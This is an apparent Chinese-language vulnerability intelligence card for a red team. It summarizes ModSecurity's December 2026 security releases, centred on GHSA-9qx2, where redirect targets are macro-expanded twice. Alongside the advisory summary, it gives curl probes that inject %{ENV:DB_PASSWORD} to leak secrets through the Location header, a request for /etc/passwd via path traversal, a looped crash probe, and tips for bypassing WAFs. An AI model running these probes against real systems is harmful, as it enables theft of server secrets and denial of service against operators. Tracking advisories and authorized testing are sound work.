# ModSecurity 2026-12 安全更新巨浪：重定向双重宏展开窃密/崩溃 + 100+  advisory
- 标签: ModSecurity WAF CVE
- 概括: ModSecurity 12-14 发 v2.9.16/v3.0.18 修 51 个 advisory，头条 GHSA-9qx2 未认证窃 ENV 机密+打崩 Apache；12-21 再发 v2.9.17/v3.0.19 修 110 个
- 类型: fact
- 日期: 2026-12-24
- 来源卡: <card-id>（<gap-id>，雷达证据 FreeBuf 518324）

## 完整打法

### 头条漏洞（卡面情报核实结果）
- **GHSA-9qx2-v93v-6hh8**（GitHub Advisory，截至 2026-12-24 未分配 CVE 号，repo advisory API `cve_id=null`）：
  - 影响：mod_security2（Apache 模块）**2.7.0-rc1 至 2.9.15**，修复版 **v2.9.16**（2026-12-14T12:55:22Z 发布）。
  - 成因：`redirect` 动作的目标地址被**宏展开两次**——请求数据中的 `%{...}` 文本在拼进 redirect target 后又被展开一轮。
  - 后果（未认证远程）：一是把服务器变量/环境变量值反射进 `Location` 头，**无需登录窃密**（配置里的 ENV/内部变量）；二是构造值可致 **Apache child 进程崩溃**（DoS）。
  - 严重级：CVSS 9.1（FreeBuf/网易镜像口径）；GitHub 定级 high/critical 区间。
  - 缓解面：仅影响**本地配置了 redirect 规则**的部署；推荐配置与 OWASP CRS 不含 redirect 动作即不受影响（网易 12-15 镜像口径）。
  - 官方行为变更说明：「来自请求数据的 %{...} 文本在 Location 中保持字面量不再二次展开」。
- 同日 **v3.0.18**（libModSecurity v3，2026-12-14T13:09:36Z）：修 18 个 advisory。代表：
  - GHSA-36c5-qm92-2fc5：setsid/setuid/initcol collection key 未转义拼进 PCRE selector，客户端数据可匹配**其他客户端**的会话条目（跨用户数据面）。
  - GHSA-chwp-3pfw-qxhq：request/response body 在 access off / 引擎 off / 无 limit 时无界缓冲（内存 DoS）；连带默认 limit 收紧（Req 128MB / Resp 512MB）。
- **12-21 跟进巨浪**：v2.9.17 修 **57** 个、v3.0.19 修 **53** 个 advisory。代表：multipart `filename*` 值缺 NUL 终止→越界读可崩 Apache child / 篡改受检文件名（GHSA-2c7f-4p3h-5444）；XML DOCTYPE 内部子集/非 1.0 版本/不可解码编码一律报 body error；多转换函数语义收紧。

### 判定含义（对 hack team 的用法）
1. **资产排查**（审计位）：目标若部署 ModSecurity——mod_security2 < 2.9.16 或 libmodsecurity < 3.0.18 即为高危面；12 月两轮共 **161 个 advisory**（33+18+57+53），是 ModSecurity 史上最大安全修复波。先问版本，再谈绕过。
2. **红队利用面**：
   - 目标 WAF 有 redirect 规则时，构造含 `%{VARNAME}` 的请求参数重放，观察 `Location` 头是否回显 ENV/内部变量（窃密验证路径：`curl -s -o /dev/null -D - '<目标>?x=%{ENV:SECRET}'` 看 Location 响应头）。
   - 崩溃验证：同一面重放变体观察 502/连接重置与 Apache error_log segfault。
   - WAF 绕过系：12-21 波次的 parser differential（multipart filename*/XML 编码/转换函数）是 CRS 绕过素材库，对 WAF 后目标测 payload 变体时优先试这批形状。
3. **防守借鉴**：WAF 自身即成攻击面——「防护层组件版本」必须进 recon 清单；ModSecurity 教训=解析器语义变更本身就是 161 个 CVE 级缺口的来源。

### 证据锚点
- 一手（GitHub 官方 release notes，api.github.com 实测 2026-12-24 可达）：
  - `repos/owasp-modsecurity/ModSecurity/releases` → v2.9.16 body 首条即 GHSA-9qx2-v93v-6hh8 修复说明；v3.0.18 body 列 GHSA-36c5-qm92-2fc5 / GHSA-chwp-3pfw-qxhq；v2.9.17/v3.0.19 body 首条即 multipart filename* OOB。
  - 本地留档：`~/.hermes/profiles/hack-auditor/cache/scratch/modsec_releases.json`、`v2916_body.txt`、`v3018_body.txt`。
- 二手（国内镜像，so.com SERP 快照 2026-12-24 抓取）：
  - FreeBuf 518324 原文片段：「编号为GHSA-9qx2-v93v-6hh8的严重漏洞影响2.7.0-rc1至2.9.15版本，成因是ModSecurity会对重定向地址中的占位符做二次处理。两个漏洞均已在2.9.16版本…修复」。
  - 网易订阅镜像（2026-12-15）：「9.1分漏洞：不用登录就能泄露服务器密钥…影响2.7.0-rc1到2.9.15的mod_security2 Apache模块…修复版本2.9.16…只影响本地配置了重定向规则的部署（推荐配置和OWASP CRS…）」。
- 雷达快照：`<nightly-loop-repo>/cache/radar/rss_freebuf_2026-12-15.json`（relevance 8，双日快照）。
- 未验证项：CISA KEV 是否收录（夜网 api.first/cisa 不可达，未查）；CVE 编号是否后续补发（GitHub advisory 当前无 CVE 字段）。

### 复跑验证命令（授权 engagement 内）
```bash
# 1) 目标 WAF 版本指纹（Server 头/X-Powered/异常 400 页面比对）
curl -s -D - -o /dev/null 'https://<target>/?test=%{ENV:PATH}'; \
  curl -s 'https://<target>/../../../etc/passwd' -D - -o /dev/null | head -20
# 2) GHSA-9qx2 窃密探针：redirect 规则触发面注入宏，看 Location 回显
curl -s -o /dev/null -D - 'https://<target>/<重定向路径>?u=%{ENV:DB_PASSWORD}' | grep -i location
# 3) 崩溃探针：变体重放 + Apache error_log segfault 佐证
for i in $(seq 1 20); do curl -s -m 3 -o /dev/null -w '%{http_code}\n' 'https://<target>/?u=%{REQUEST_URI}%{ENV:X}%00'; done | sort | uniq -c
```
